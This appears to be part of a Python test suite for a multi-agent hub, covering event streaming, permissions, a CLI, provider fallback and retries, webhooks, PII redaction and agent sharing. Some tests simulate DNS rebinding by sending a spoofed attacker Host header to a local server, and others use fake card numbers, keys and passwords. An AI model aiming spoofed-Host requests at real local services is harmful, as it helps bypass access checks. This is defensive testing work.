        url = f"http://127.0.0.1:{self.port}/events?token={self.server_module.TOKEN}"
        stream = urllib.request.urlopen(url, timeout=10)
        try:
            opening = stream.readline().decode("utf-8")
            self.assertTrue(
                opening.startswith("retry:"),
                "the server must set the browser's retry interval",
            )
            stream.readline()
            first = json.loads(stream.readline().decode("utf-8")[6:])
            self.assertEqual(first["kind"], "snapshot")
            stream.readline()
            self.call("POST", "/api/rooms", {"name": "Sala SSE"})
            seen = []
            for _ in range(3):
                line = stream.readline().decode("utf-8")
                if line.startswith("data:"):
                    seen.append(json.loads(line[6:])["kind"])
                    break
            self.assertEqual(seen, ["rooms"], "creating a room must reach every watcher")
        finally:
            stream.close()

    def test_the_stream_is_closed_without_the_token(self):
        with self.assertRaises(urllib.error.HTTPError) as caught:
            urllib.request.urlopen(f"http://127.0.0.1:{self.port}/events?token=x", timeout=10)
        self.assertEqual(caught.exception.code, 403)
        # Un HTTPError e' anche una risposta: senza close() la socket resta
        # aperta e a fine suite esce "ResourceWarning: unclosed socket".
        caught.exception.close()

    def raw(self, path: str, host: str, token: bool = True):
        connection = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        headers = {"Host": host}
        if token:
            headers["X-Hub-Token"] = self.server_module.TOKEN
        try:
            connection.request("GET", path, headers=headers)
            response = connection.getresponse()
            response.read()
            return response.status
        finally:
            connection.close()

    def test_a_rebound_host_is_refused_even_with_the_right_token(self):
        self.assertEqual(self.raw("/api/state", "127.0.0.1"), 200)
        self.assertEqual(
            self.raw("/api/state", "attaccante.example"),
            403,
            "DNS rebinding: the Host header is the only thing that"
            " tells this request apart from a legitimate one",
        )

    def test_the_page_does_not_hand_the_token_to_a_rebound_host(self):
        self.assertEqual(self.raw("/", "127.0.0.1", token=False), 200)
        self.assertEqual(
            self.raw("/", "attaccante.example", token=False),
            403,
            "the page carries the token, so it needs the same guard",
        )

    def test_the_stream_refuses_a_rebound_host(self):
        self.assertEqual(
            self.raw(
                f"/events?token={self.server_module.TOKEN}",
                "attaccante.example",
                token=False,
            ),
            403,
        )

    def test_a_watcher_that_falls_behind_is_told_to_start_again(self):
        channel: queue.Queue = queue.Queue(maxsize=1)
        channel.put_nowait("vecchio")
        with self.server_module.SUBSCRIBERS_LOCK:
            self.server_module.SUBSCRIBERS.append(channel)
        try:
            self.server_module.publish({"kind": "test"})
        finally:
            with self.server_module.SUBSCRIBERS_LOCK:
                self.server_module.SUBSCRIBERS.remove(channel)
        self.assertIs(
            channel.get_nowait(),
            self.server_module.RESYNC,
            "a full queue must end in a reconnection, not in silence",
        )

    def test_the_models_route_serves_the_catalogue_of_a_service(self):
        _, body = self.call("GET", "/api/models?provider=deepseek")
        self.assertIn("deepseek-v4-pro", body["models"])
        _, unknown = self.call("GET", "/api/models?provider=boh")
        self.assertEqual(unknown["models"], [])

    def test_the_options_route_serves_the_menus_in_one_go(self):
        _, body = self.call("GET", "/api/options")
        for key in (
            "providers",
            "capabilitySuggestions",
            "agentParams",
            "recipes",
            "mcpCatalog",
            "tts",
        ):
            self.assertIn(key, body)
        ids = {row["id"] for row in body["providers"]}
        self.assertIn("anthropic", ids)
        self.assertIn("gemini", ids)  # via litellm, non solo il CATALOG
        self.assertIn("azure", ids)
        anthropic = next(row for row in body["providers"] if row["id"] == "anthropic")
        self.assertTrue(anthropic["needsKey"])
        self.assertIn("claude-sonnet-5", anthropic["models"])
        self.assertTrue(any(p["key"] == "temperature" for p in body["agentParams"]["api"]))

    def test_the_catalogue_route_lists_the_curated_mcp_servers(self):
        _, body = self.call("GET", "/api/catalog")
        self.assertIn("entries", body)
        names = {row["key"] for row in body["entries"]}
        self.assertIn("fetch", names)
        self.assertIn("filesystem", names)
        self.assertTrue(all("command" in row for row in body["entries"]))

    def test_the_models_table_serves_each_service_with_prices(self):
        _, body = self.call("GET", "/api/models/table")
        self.assertIn("providers", body)
        self.assertIn("asOf", body)
        ids = {row["id"] for row in body["providers"]}
        self.assertIn("anthropic", ids)
        anthropic = next(row for row in body["providers"] if row["id"] == "anthropic")
        self.assertTrue(anthropic["needsKey"])
        sonnet = next(m for m in anthropic["models"] if m["id"] == "claude-sonnet-5")
        self.assertIsNotNone(sonnet["in"])
        self.assertIsNotNone(sonnet["out"])
        # un servizio senza riga nel listino non inventa un prezzo
        openai = next(row for row in body["providers"] if row["id"] == "openai")
        gpt = next(m for m in openai["models"] if m["id"] == "gpt-4o")
        self.assertIsNone(gpt["in"])

    def test_the_observability_route_returns_the_trace(self):
        self.server_module.STORE.add_message(
            "agent:obs",
            "agent",
            "OsservatoreTest",
            "ciao traccia",
            tokens_in=100,
            tokens_out=50,
            cost_usd=0.001,
            ms=120,
        )
        _, body = self.call("GET", "/api/observability?limit=1000")
        self.assertIn("summary", body)
        found = next(m for m in body["messages"] if m["author"] == "OsservatoreTest")
        self.assertEqual(found["agentName"], "OsservatoreTest")
        self.assertEqual(found["ms"], 120)
        self.assertEqual(found["tokensOut"], 50)
        self.assertEqual(found["tokensIn"], 100)

    def test_the_prompts_route_roundtrips_a_saved_prompt(self):
        status, body = self.call(
            "POST",
            "/api/prompts",
            {"title": "revisione", "text": "rivedi questo codice"},
        )
        self.assertEqual(status, 200)
        pid = body["prompt"]["id"]
        _, listed = self.call("GET", "/api/prompts")
        self.assertIn("revisione", [p["title"] for p in listed["prompts"]])
        _, gone = self.call("DELETE", "/api/prompts/" + pid)
        self.assertEqual(gone["deleted"], pid)
        _, empty = self.call("GET", "/api/prompts")
        self.assertEqual(empty["prompts"], [])

    def test_the_knowledge_route_roundtrips_and_searches(self):
        status, body = self.call(
            "POST",
            "/api/knowledge",
            {"title": "Guida", "text": "il server ascolta sulla porta 8801"},
        )
        self.assertEqual(status, 200)
        doc_id = body["document"]["id"]
        _, listed = self.call("GET", "/api/knowledge")
        self.assertIn("Guida", [d["title"] for d in listed["documents"]])
        _, found = self.call("POST", "/api/knowledge/search", {"query": "porta del server"})
        self.assertTrue(found["results"])
        _, gone = self.call("DELETE", "/api/knowledge/" + doc_id)
        self.assertEqual(gone["deleted"], doc_id)

    def test_the_files_routes_list_read_and_save(self):
        folder = tempfile.mkdtemp()
        Path(folder, "esempio.py").write_bytes("x = 1\n".encode("utf-8"))
        self.call("POST", "/api/settings", {"key": "cartella_progetto", "value": folder})

        _, tree = self.call("GET", "/api/files/tree")
        self.assertIn("esempio.py", [row["path"] for row in tree["entries"]])

        _, opened = self.call("GET", "/api/files?path=esempio.py")
        self.assertEqual(opened["text"], "x = 1\n")

        status, saved = self.call(
            "POST",
            "/api/files",
            {
                "path": "esempio.py",
                "text": "x = 2\n",
                "mtime": opened["mtime"],
                "sha256": opened["sha256"],
            },
        )
        self.assertEqual(status, 200)
        self.assertEqual(Path(folder, "esempio.py").read_text(encoding="utf-8"), "x = 2\n")

        status, refused = self.call(
            "POST",
            "/api/files",
            # impronta del contenuto: il conflitto si vede anche se i due
            # salvataggi cadono nello stesso millisecondo (CI veloce)
            {
                "path": "esempio.py",
                "text": "x = 3\n",
                "mtime": opened["mtime"],
                "sha256": opened["sha256"],
            },
        )
        self.assertEqual(status, 409, "non sovrascrive una versione piu' nuova")
        self.assertIn("cambiato", refused["error"])
        self.call("POST", "/api/settings", {"key": "cartella_progetto", "value": ""})

    def test_the_ledger_is_readable_and_verifiable_over_http(self):
        self.call("POST", "/api/permissions", {"key": "memoria", "state": "on"})
        _, body = self.call("GET", "/api/ledger?limit=10")
        self.assertIn("rows", body)
        self.assertIn("head", body)
        _, check = self.call("GET", "/api/ledger/verify")
        self.assertTrue(check["ok"], check)

    def test_there_is_no_way_to_write_into_the_ledger(self):
        status, _ = self.call("POST", "/api/ledger", {"rows": []})
        self.assertEqual(status, 404, "il registro si legge e basta")

    def test_the_panel_route_carries_everything_the_page_draws(self):
        status, body = self.call("GET", "/api/panel")
        self.assertEqual(status, 200)
        for key in (
            "capabilities",
            "settings",
            "global",
            "agents",
            "waiting",
            "audit",
            "proposals",
            "servers",
            "spentToday",
            "paused",
        ):
            self.assertIn(key, body)

    def test_a_permission_can_be_changed_for_everyone_or_for_one(self):
        _, created = self.call("POST", "/api/agents", {"name": "Permessi"})
        agent_id = created["agent"]["id"]

        self.call("POST", "/api/permissions", {"key": "comandi", "state": "on"})
        _, panel = self.call("GET", "/api/panel")
        self.assertEqual(panel["global"]["comandi"], "on")

        self.call(
            "POST",
            "/api/permissions",
            {"key": "comandi", "state": "off", "agent": agent_id},
        )
        _, panel = self.call("GET", "/api/panel")
        mine = [a for a in panel["agents"] if a["id"] == agent_id][0]
        self.assertEqual(mine["states"]["comandi"], "off")

        self.call(
            "POST",
            "/api/permissions",
            {"key": "comandi", "state": None, "agent": agent_id},
        )
        _, panel = self.call("GET", "/api/panel")
        mine = [a for a in panel["agents"] if a["id"] == agent_id][0]
        self.assertEqual(mine["states"]["comandi"], "on", "torna a seguire il generale")
        self.call("POST", "/api/permissions", {"key": "comandi", "state": "off"})

    def test_an_invented_permission_or_setting_is_refused(self):
        status, _ = self.call("POST", "/api/permissions", {"key": "volare", "state": "on"})
        self.assertEqual(status, 400)
        status, _ = self.call("POST", "/api/settings", {"key": "colore", "value": 3})
        self.assertEqual(status, 400)

    def test_the_brake_and_the_knobs_are_saved(self):
        self.call("POST", "/api/settings", {"key": "pausa", "value": True})
        _, panel = self.call("GET", "/api/panel")
        self.assertTrue(panel["paused"])
        self.call("POST", "/api/settings", {"key": "pausa", "value": False})

        _, answer = self.call("POST", "/api/settings", {"key": "tetto_giorno", "value": 5})
        self.assertEqual(answer["value"], 5.0)
        self.call("POST", "/api/settings", {"key": "tetto_giorno", "value": 0})

    def test_every_change_leaves_a_trace(self):
        self.call("POST", "/api/permissions", {"key": "memoria", "state": "ask"})
        _, body = self.call("GET", "/api/audit?limit=5")
        self.assertTrue(any(r["kind"] == "memoria" for r in body["audit"]))
        self.call("POST", "/api/permissions", {"key": "memoria", "state": "on"})

    def test_the_costs_route_answers_with_the_table_and_its_origins(self):
        _, body = self.call("GET", "/api/costs")
        for key in ("byAgent", "byDay", "unpriced", "pricing"):
            self.assertIn(key, body)
        self.assertIn("asOf", body["pricing"])

    def test_memories_can_be_written_read_and_forgotten_over_http(self):
        _, created = self.call("POST", "/api/agents", {"name": "Memoria"})
        agent_id = created["agent"]["id"]

        status, added = self.call(
            "POST",
            "/api/memories",
            {"agent": agent_id, "text": "si consegna il venerdi"},
        )
        self.assertEqual(status, 200)
        self.assertEqual(added["memory"]["kind"], "appunto")

        _, listed = self.call("GET", "/api/memories?agent=" + agent_id)
        self.assertEqual([m["text"] for m in listed["memories"]], ["si consegna il venerdi"])

        _, gone = self.call("POST", "/api/memories/forget", {"agent": agent_id, "text": "venerdi"})
        self.assertEqual(gone["forgotten"], 1)

    def test_an_empty_memory_is_refused_and_a_ghost_agent_too(self):
        _, created = self.call("POST", "/api/agents", {"name": "Vuoto"})
        status, _ = self.call(
            "POST", "/api/memories", {"agent": created["agent"]["id"], "text": "  "}
        )
        self.assertEqual(status, 400)
        status, _ = self.call("GET", "/api/memories?agent=ffffffffffff")
        self.assertEqual(status, 404)

    def test_a_room_created_over_http_keeps_its_members(self):
        _, one = self.call("POST", "/api/agents", {"name": "Uno"})
        _, two = self.call("POST", "/api/agents", {"name": "Due"})
        members = [two["agent"]["id"], one["agent"]["id"]]
        _, room = self.call("POST", "/api/rooms", {"name": "Sala HTTP", "members": members})
        self.assertEqual(room["room"]["members"], members)

    def test_clearing_a_thread_empties_it(self):
        _, created = self.call("POST", "/api/agents", {"name": "Pulito"})
        thread = "agent:" + created["agent"]["id"]
        self.call("POST", "/api/threads/clear", {"thread": thread})
        _, body = self.call("GET", f"/api/messages?thread={thread}")
        self.assertEqual(body["messages"], [])


class TestCli(ServerCase):
    """The command line, against the same running server."""

    def cli(self, *argv) -> tuple[int, str]:
        from ryzhuk_os import cli

        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = cli.main(
                [
                    "--url",
                    f"http://127.0.0.1:{self.port}",
                    "--token",
                    self.server_module.TOKEN,
                    *argv,
                ]
            )
        return code, out.getvalue()

    def test_a_number_on_the_command_line_stays_a_number(self):
        from ryzhuk_os import cli

        self.assertEqual(cli._typed("8000"), 8000)
        self.assertEqual(cli._typed("0.5"), 0.5)
        self.assertIs(cli._typed("si"), True)
        self.assertIs(cli._typed("no"), False)
        self.assertEqual(cli._typed("python script.py"), "python script.py")

    def test_an_agent_can_be_created_and_then_changed(self):
        code, out = self.cli(
            "add",
            "--name",
            "DaRiga",
            "--kind",
            "terminal",
            "--param",
            "command=echo ciao",
            "--param",
            "timeoutSeconds=30",
        )
        self.assertEqual(code, 0)
        self.assertIn("pronto", out)

        code, out = self.cli("set", "DaRiga", "--role", "ripete", "--param", "contextBudget=8000")
        self.assertEqual(code, 0)

        _, body = self.call("GET", "/api/agents")
        agent = [a for a in body["agents"] if a["name"] == "DaRiga"][0]
        self.assertEqual(agent["role"], "ripete")
        self.assertEqual(agent["params"]["contextBudget"], 8000)
        self.assertEqual(agent["params"]["timeoutSeconds"], 30)
        self.assertEqual(
            agent["params"]["command"],
            "echo ciao",
            "changing one parameter must not lose the others",
        )

    def test_disabling_an_agent_from_the_command_line(self):
        self.cli(
            "add",
            "--name",
            "DaSpegnere",
            "--kind",
            "terminal",
            "--param",
            "command=echo x",
        )
        code, _ = self.cli("set", "DaSpegnere", "--enabled", "no")
        self.assertEqual(code, 0)
        _, body = self.call("GET", "/api/agents")
        agent = [a for a in body["agents"] if a["name"] == "DaSpegnere"][0]
        self.assertFalse(agent["enabled"])

    def test_the_costs_command_prints_a_table_with_its_total(self):
        code, out = self.cli("costs")
        self.assertEqual(code, 0)
        self.assertTrue("niente da contare" in out or "TOTALE" in out)

    def test_a_connector_is_configured_listed_probed_and_removed(self):
        command = _server_command(LEGACY_SERVER)
        code, out = self.cli(
            "server-add", "--name", "prova", "--command", command, "--env", "TOKEN=xyz"
        )
        self.assertEqual(code, 0, out)
        self.assertIn("configurato", out)

        code, listed = self.cli("servers")
        self.assertEqual(code, 0)
        self.assertIn("prova", listed)
        self.assertIn("TOKEN", listed, "i nomi delle variabili si vedono")
        self.assertNotIn("xyz", listed, "i valori no")

        code, found = self.cli("server-tools", "prova")
        self.assertEqual(code, 0, found)
        self.assertIn("saluta", found)

        code, gone = self.cli("server-remove", "prova")
        self.assertEqual(code, 0)
        _, after = self.cli("servers")
        self.assertIn("nessun connettore", after)
        connectors.shutdown()

    def test_a_connector_that_does_not_answer_is_reported_as_such(self):
        self.cli("server-add", "--name", "rotto", "--command", "comando-che-non-esiste-42")
        code, out = self.cli("server-tools", "rotto")
        self.assertEqual(code, 1)
        self.assertIn("non risponde", out)
        self.cli("server-remove", "rotto")

    def test_the_memory_command_writes_lists_and_forgets(self):
        self.cli("add", "--name", "Mnemo", "--kind", "terminal", "--param", "command=echo x")
        code, out = self.cli("memory", "Mnemo", "--remember", "il capitolato cambia il lunedi")
        self.assertEqual(code, 0)
        self.assertIn("il capitolato cambia il lunedi", out)
        _, after = self.cli("memory", "Mnemo", "--forget", "capitolato")
        self.assertIn("tolte 1", after)
        _, empty = self.cli("memory", "Mnemo")
        self.assertIn("non ricorda nulla", empty)

    def test_changing_nothing_is_reported_as_nothing(self):
        self.cli("add", "--name", "Immobile")
        code, out = self.cli("set", "Immobile")
        self.assertEqual(code, 1)
        self.assertIn("niente da cambiare", out)


class FlakyProvider(FakeProvider):
    """Fallisce per un agente preciso, risponde per tutti gli altri."""

    def __init__(self, broken: str, **kwargs):
        super().__init__(**kwargs)
        self.broken = broken

    def __call__(self, agent, secret, system, messages, on_chunk, *rest, **kw):
        if agent["name"] == self.broken:
            self.calls.append({"agent": agent["name"], "system": system, "messages": messages})
            raise ProviderError("servizio non raggiungibile")
        return super().__call__(agent, secret, system, messages, on_chunk, *rest, **kw)


class RetryProvider(FakeProvider):
    """Errore transitorio per i primi N colpi su un agente, poi risponde."""

    def __init__(self, broken: str, failures: int, **kwargs):
        super().__init__(**kwargs)
        self.broken = broken
        self.failures = failures

    def __call__(
        self,
        agent,
        secret,
        system,
        messages,
        on_chunk,
        cancelled=lambda: False,
        register=lambda _p: None,
    ):
        self.calls.append({"agent": agent["name"], "system": system, "messages": messages})
        if agent["name"] == self.broken and self.failures > 0:
            self.failures -= 1
            raise ProviderError("HTTP 429: troppo traffico", retryable=True)
        on_chunk(self.reply(agent, messages))
        if self.usage is not None:
            return dict(self.usage)
        return {"tokensIn": 3, "tokensOut": 4}


class TestRiserva(HubCase):
    """Quando un servizio non risponde, il turno passa alla riserva."""

    def _pair(self, **primary):
        backup = self.store.add_agent(
            name="Vice", kind="api", provider="anthropic", model="claude-sonnet-5"
        )
        fields = {
            "name": "Primo",
            "kind": "api",
            "provider": "openai",
            "model": "gpt-mai-visto",
        }
        fields.update(primary)
        fields.setdefault("params", {"riserva": "Vice"})
        return self.store.add_agent(**fields), backup

    def test_the_backup_answers_when_the_first_service_is_down(self):
        fake = self.install(FlakyProvider("Primo"))
        agent, backup = self._pair()
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        reply = self.store.messages(thread)[-1]
        self.assertEqual(reply["role"], "agent")
        self.assertIn("[Vice]", reply["text"])
        self.assertEqual([c["agent"] for c in fake.calls], ["Primo", "Vice"])

    def test_without_a_backup_the_failure_stays_a_failure(self):
        self.install(FlakyProvider("Primo"))
        agent, _ = self._pair(params={})
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        self.assertEqual(self.store.messages(thread)[-1]["role"], "error")

    def test_a_disabled_backup_is_not_used(self):
        self.install(FlakyProvider("Primo"))
        agent, backup = self._pair()
        self.store.update_agent(backup["id"], enabled=0)
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        self.assertEqual(self.store.messages(thread)[-1]["role"], "error")

    def test_an_agent_cannot_be_its_own_backup(self):
        agent, _ = self._pair(params={"riserva": "Primo"})
        self.assertIsNone(self.hub.backup_for(agent))

    def test_the_swap_is_written_in_the_ledger_and_the_chain_holds(self):
        self.install(FlakyProvider("Primo"))
        agent, _ = self._pair()
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        rows = [r for r in self.store.audit(50) if r["kind"] == "riserva"]
        self.assertEqual(len(rows), 1)
        self.assertIn("Primo", rows[0]["detail"])
        self.assertIn("Vice", rows[0]["detail"])
        self.assertTrue(self.store.ledger.verify()["ok"])

    def test_the_bill_follows_the_model_that_actually_answered(self):
        self.install(FlakyProvider("Primo", usage={"tokensIn": 120_000, "tokensOut": 900}))
        agent, _ = self._pair()
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        reply = self.store.messages(thread)[-1]
        # il modello del primo non ha listino: se il conto e' calcolato, e'
        # stato calcolato su quello della riserva.
        self.assertEqual(reply["costSource"], "listino")
        self.assertGreater(reply["costUsd"], 0)


class TestRetry(HubCase):
    """Gli errori transitori si ritentano, prima di cadere sulla riserva."""

    def _agent(self, **params):
        return self.store.add_agent(
            name="Primo", kind="api", provider="openai", model="m", params=params
        )

    def _call(self, agent, provider):
        self.install(provider)
        with mock.patch("ryzhuk_os.hub.time.sleep", return_value=None):
            return self.hub._provider_call(
                agent,
                "system",
                [{"role": "user", "content": [{"text": "x"}]}],
                lambda *_: None,
                lambda: False,
                lambda _p: None,
            )

    def test_retries_are_two_for_api_and_zero_for_terminal(self):
        self.assertEqual(self.hub._retries_for({"kind": "api", "params": {}}), 2)
        self.assertEqual(self.hub._retries_for({"kind": "terminal", "params": {}}), 0)
        self.assertEqual(self.hub._retries_for({"kind": "api", "params": {"retries": 5}}), 5)
        self.assertEqual(self.hub._retries_for({"kind": "terminal", "params": {"retries": 1}}), 1)

    def test_a_transient_error_is_retried_then_succeeds(self):
        agent = self._agent()
        fake = RetryProvider("Primo", failures=2)
        usage, who = self._call(agent, fake)
        self.assertEqual(who["name"], "Primo")
        self.assertEqual(len(fake.calls), 3)  # due errori + la risposta

    def test_a_permanent_error_is_not_retried(self):
        agent = self._agent()
        fake = FlakyProvider("Primo")
        with self.assertRaises(ProviderError):
            self._call(agent, fake)
        self.assertEqual(len(fake.calls), 1)

    def test_retries_zero_disables_the_retry(self):
        agent = self._agent(retries=0)
        fake = RetryProvider("Primo", failures=99)
        with self.assertRaises(ProviderError):
            self._call(agent, fake)
        self.assertEqual(len(fake.calls), 1)

    def test_after_retries_it_falls_back_to_the_backup(self):
        agent = self._agent(riserva="Vice")
        self.store.add_agent(name="Vice", kind="api", provider="anthropic", model="claude-sonnet-5")
        fake = RetryProvider("Primo", failures=99)
        usage, who = self._call(agent, fake)
        self.assertEqual(who["name"], "Vice")
        primari = [c for c in fake.calls if c["agent"] == "Primo"]
        self.assertEqual(len(primari), 3)  # un colpo + due ritentativi


class TestCatalog(unittest.TestCase):
    """Il catalogo MCP curato: dati completi e coerenti, senza doppioni."""

    def test_every_entry_has_the_fields_the_page_reads(self):
        entries = catalog.all_entries()
        self.assertGreaterEqual(len(entries), 29)
        required = (
            "key",
            "name",
            "description",
            "category",
            "command",
            "env",
            "argLabel",
            "danger",
            "note",
        )
        for row in entries:
            for field in required:
                self.assertIn(field, row, f"{row.get('key')} senza {field}")
            self.assertTrue(row["command"].strip(), f"{row['key']} senza comando")

    def test_no_duplicate_keys_or_names(self):
        entries = catalog.all_entries()
        keys = [row["key"] for row in entries]
        names = [row["name"] for row in entries]
        self.assertEqual(len(keys), len(set(keys)))
        self.assertEqual(len(names), len(set(names)))

    def test_all_entries_returns_a_copy_not_the_original(self):
        entries = catalog.all_entries()
        entries[0]["name"] = "manomesso"
        self.assertNotEqual(catalog.ENTRIES[0]["name"], "manomesso")


class _ImmediateThread:
    """Un filo che parte subito, per verificare i canali senza aspettare."""

    def __init__(self, target=None, args=(), daemon=None):
        self._target = target
        self._args = args

    def start(self):
        self._target(*self._args)


class TestNotify(unittest.TestCase):
    """I canali di avviso oltre alla pagina: pushover ed email."""

    def test_notify_dispatches_to_pushover_and_email(self):
        seen = []
        with (
            mock.patch("ryzhuk_os.alerts._pushover") as push,
            mock.patch("ryzhuk_os.alerts._email") as mail,
        ):
            alert = alert_module.notify(
                seen.append,
                "prova",
                "ciao",
                "attenzione",
                pushover="u1:t1",
                smtp={"host": "h", "to": "a@b.c"},
            )
        push.assert_called_once_with("u1:t1", alert)
        mail.assert_called_once_with({"host": "h", "to": "a@b.c"}, alert)
        self.assertEqual(alert["testo"], "ciao")

    def test_pushover_posts_the_message(self):
        with (
            mock.patch("ryzhuk_os.alerts.httpx.post") as post,
            mock.patch("ryzhuk_os.alerts.threading.Thread", _ImmediateThread),
        ):
            alert_module._pushover("u1:t1", {"tipo": "prova", "testo": "ciao"})
        data = post.call_args.kwargs["data"]
        self.assertEqual(data["user"], "u1")
        self.assertEqual(data["token"], "t1")
        self.assertEqual(data["message"], "ciao")

    def test_email_sends_via_smtp(self):
        with (
            mock.patch("smtplib.SMTP") as smtp,
            mock.patch("ryzhuk_os.alerts.threading.Thread", _ImmediateThread),
        ):
            alert_module._email(
                {
                    "host": "h",
                    "port": 587,
                    "to": "a@b.c",
                    "from": "x@y.z",
                    "user": "u",
                    "password": "p",
                },
                {"tipo": "prova", "testo": "ciao"},
            )
        self.assertTrue(smtp.called)


class TestEvents(unittest.TestCase):
    """Il bus di eventi in uscita, con la firma HMAC."""

    def test_signature_is_an_hmac_of_the_body(self):
        raw = b'{"event": "x", "payload": {}}'
        sig = events.signature("segreto", raw)
        self.assertTrue(sig.startswith("sha256="))
        self.assertNotEqual(sig, events.signature("altro", raw))

    def test_dispatch_posts_to_matching_hooks_only(self):
        store = mock.Mock()
        store.event_hooks.return_value = [
            {"event": "missione", "url": "http://a", "secret": ""},
            {"event": "riserva", "url": "http://b", "secret": "seg"},
        ]
        with (
            mock.patch("ryzhuk_os.events.safe_http.post") as post,
            mock.patch("ryzhuk_os.events.threading.Thread", _ImmediateThread),
        ):
            events.dispatch(store, "missione", {"id": "m1"})
        self.assertEqual(post.call_count, 1)
        self.assertEqual(post.call_args.args[0], "http://a")
        # nessun gancio per "altro" -> nessuna POST
        with (
            mock.patch("ryzhuk_os.events.safe_http.post") as post2,
            mock.patch("ryzhuk_os.events.threading.Thread", _ImmediateThread),
        ):
            events.dispatch(store, "altro", {})
        self.assertEqual(post2.call_count, 0)


class TestEventsHttp(ServerCase):
    """I ganci webhook gia' salvati si vedono e si tolgono; crearli via API non si puo' piu' (S13)."""

    def test_saved_hooks_can_be_listed_without_secret_and_deleted(self):
        hook = self.server_module.STORE.add_event_hook("missione", "http://a", "seg-hmac-finto")
        status, body = self.call("GET", "/api/events/hooks")
        self.assertEqual(status, 200)
        listed = [h for h in body["hooks"] if h["id"] == hook["id"]]
        self.assertEqual(len(listed), 1)
        self.assertNotIn("secret", listed[0])
        self.assertTrue(listed[0]["hasSecret"])
        self.assertNotIn("seg-hmac-finto", json.dumps(body))

        status, body = self.call("DELETE", "/api/events/hooks/" + hook["id"])
        self.assertEqual(status, 200)
        status, body = self.call("GET", "/api/events/hooks")
        self.assertFalse(any(h["id"] == hook["id"] for h in body["hooks"]))
        status, _body = self.call("DELETE", "/api/events/hooks/" + hook["id"])
        self.assertEqual(status, 404)

    def test_creating_or_emitting_is_gone(self):
        status, _body = self.call("POST", "/api/events/hooks", {"event": "x", "url": "http://a"})
        self.assertNotEqual(status, 200)
        status, _body = self.call("POST", "/api/events/emit", {"event": "x"})
        self.assertNotEqual(status, 200)


class TestGuardrails(unittest.TestCase):
    """Redazione dei dati personali e moderazione dei contenuti."""

    def test_redact_masks_email_card_iban_and_token(self):
        text = (
            "scrivi a mario@esempio.it, carta 4111 1111 1111 1111,"
            " iban IT60X0542811101000000123456, chiave sk-abcdef123456"
        )
        out = guardrails.redact(text)
        self.assertNotIn("mario@esempio.it", out)
        self.assertNotIn("4111 1111 1111 1111", out)
        self.assertNotIn("IT60X0542811101000000123456", out)
        self.assertIn("RIMOSSO", out)

    def test_blocked_flags_a_password_in_clear(self):
        violations = guardrails.blocked("la password e' password: segretissima")
        self.assertTrue(violations)
        self.assertEqual(guardrails.blocked("tutto a posto"), [])

    def test_scrub_returns_both_the_clean_text_and_the_violations(self):
        clean, violations = guardrails.scrub("mail a mario@esempio.it e password: topsecret")
        self.assertNotIn("mario@esempio.it", clean)
        self.assertTrue(violations)


class TestGuardrailsHttp(ServerCase):
    """Le rotte dei guardrail, e la redazione sulle risposte."""

    def test_redact_route_masks_the_text(self):
        status, body = self.call(
            "POST", "/api/guardrails/redact", {"text": "mail a mario@esempio.it"}
        )
        self.assertEqual(status, 200)
        self.assertNotIn("mario@esempio.it", body["text"])

    def test_check_route_lists_the_violations(self):
        status, body = self.call("POST", "/api/guardrails/check", {"text": "password: pippo"})
        self.assertEqual(status, 200)
        self.assertTrue(body["violations"])

    def test_messages_are_redacted_when_the_knob_is_on(self):
        agent = self.server_module.STORE.add_agent(name="Dora", kind="api", provider="p", model="m")
        self.server_module.STORE.add_message(
            "agent:" + agent["id"], "agent", "Dora", "scrivi a mario@esempio.it"
        )
        self.server_module.STORE.set_setting("redazione_pii", True)
        try:
            status, body = self.call("GET", "/api/messages?thread=agent:" + agent["id"])
        finally:
            self.server_module.STORE.set_setting("redazione_pii", False)
        self.assertEqual(status, 200)
        self.assertNotIn("mario@esempio.it", body["messages"][0]["text"])


class TestSharing(unittest.TestCase):
    """Un agente condiviso e' visibile agli altri operatori."""

    def setUp(self):
        self.store = _temp_store()

    def test_an_operator_sees_only_their_own_and_the_shared_ones(self):
        self.store.add_agent(name="Mio", kind="api", provider="p", model="m", owner="alice")
        self.store.add_agent(
            name="Condiviso",
            kind="api",
            provider="p",
            model="m",
            owner="bob",
            shared=True,
        )
        self.store.add_agent(name="Altrui", kind="api", provider="p", model="m", owner="bob")
        names = {a["name"] for a in self.store.agents(owner="alice")}
        self.assertIn("Mio", names)
        self.assertIn("Condiviso", names)
        self.assertNotIn("Altrui", names)

    def test_shared_can_be_toggled(self):
        agent = self.store.add_agent(name="Mio", kind="api", provider="p", model="m", owner="alice")
        self.assertFalse(agent["shared"])
        updated = self.store.update_agent(agent["id"], shared=True)
        self.assertTrue(updated["shared"])


class TestEmbeddings(unittest.TestCase):
    """I modelli di embedding veri, con la rete simulata."""

    def test_openai_embedder_returns_the_vector(self):
        # un servizio compatibile in locale: gratuito, la porta dei costi lo fa passare
        fn = embeddings_module.openai_embedder(
            "chiave", "m", "http://127.0.0.1:8000/v1", store=_temp_store()
        )
        with mock.patch("ryzhuk_os.embeddings.httpx.post") as post:
            post.return_value = mock.Mock(
                raise_for_status=lambda: None,
                json=lambda: {"data": [{"embedding": [0.1, 0.2, 0.3]}]},
            )
            self.assertEqual(fn("ciao"), [0.1, 0.2, 0.3])

    def test_ollama_embedder_returns_the_vector(self):
        fn = embeddings_module.ollama_embedder()
        with mock.patch("ryzhuk_os.embeddings.httpx.post") as post:
            post.return_value = mock.Mock(
                raise_for_status=lambda: None, json=lambda: {"embeddings": [[0.4, 0.5]]}
            )
            self.assertEqual(fn("ciao"), [0.4, 0.5])

    def test_configure_with_empty_provider_stays_local(self):
        store = mock.Mock()
        store.setting.return_value = ""
        embeddings_module.configure(store)
        vector = embeddings_module.embed("qualcosa")
        self.assertIsNotNone(vector)
        self.assertEqual(len(vector), embeddings_module.DIM)
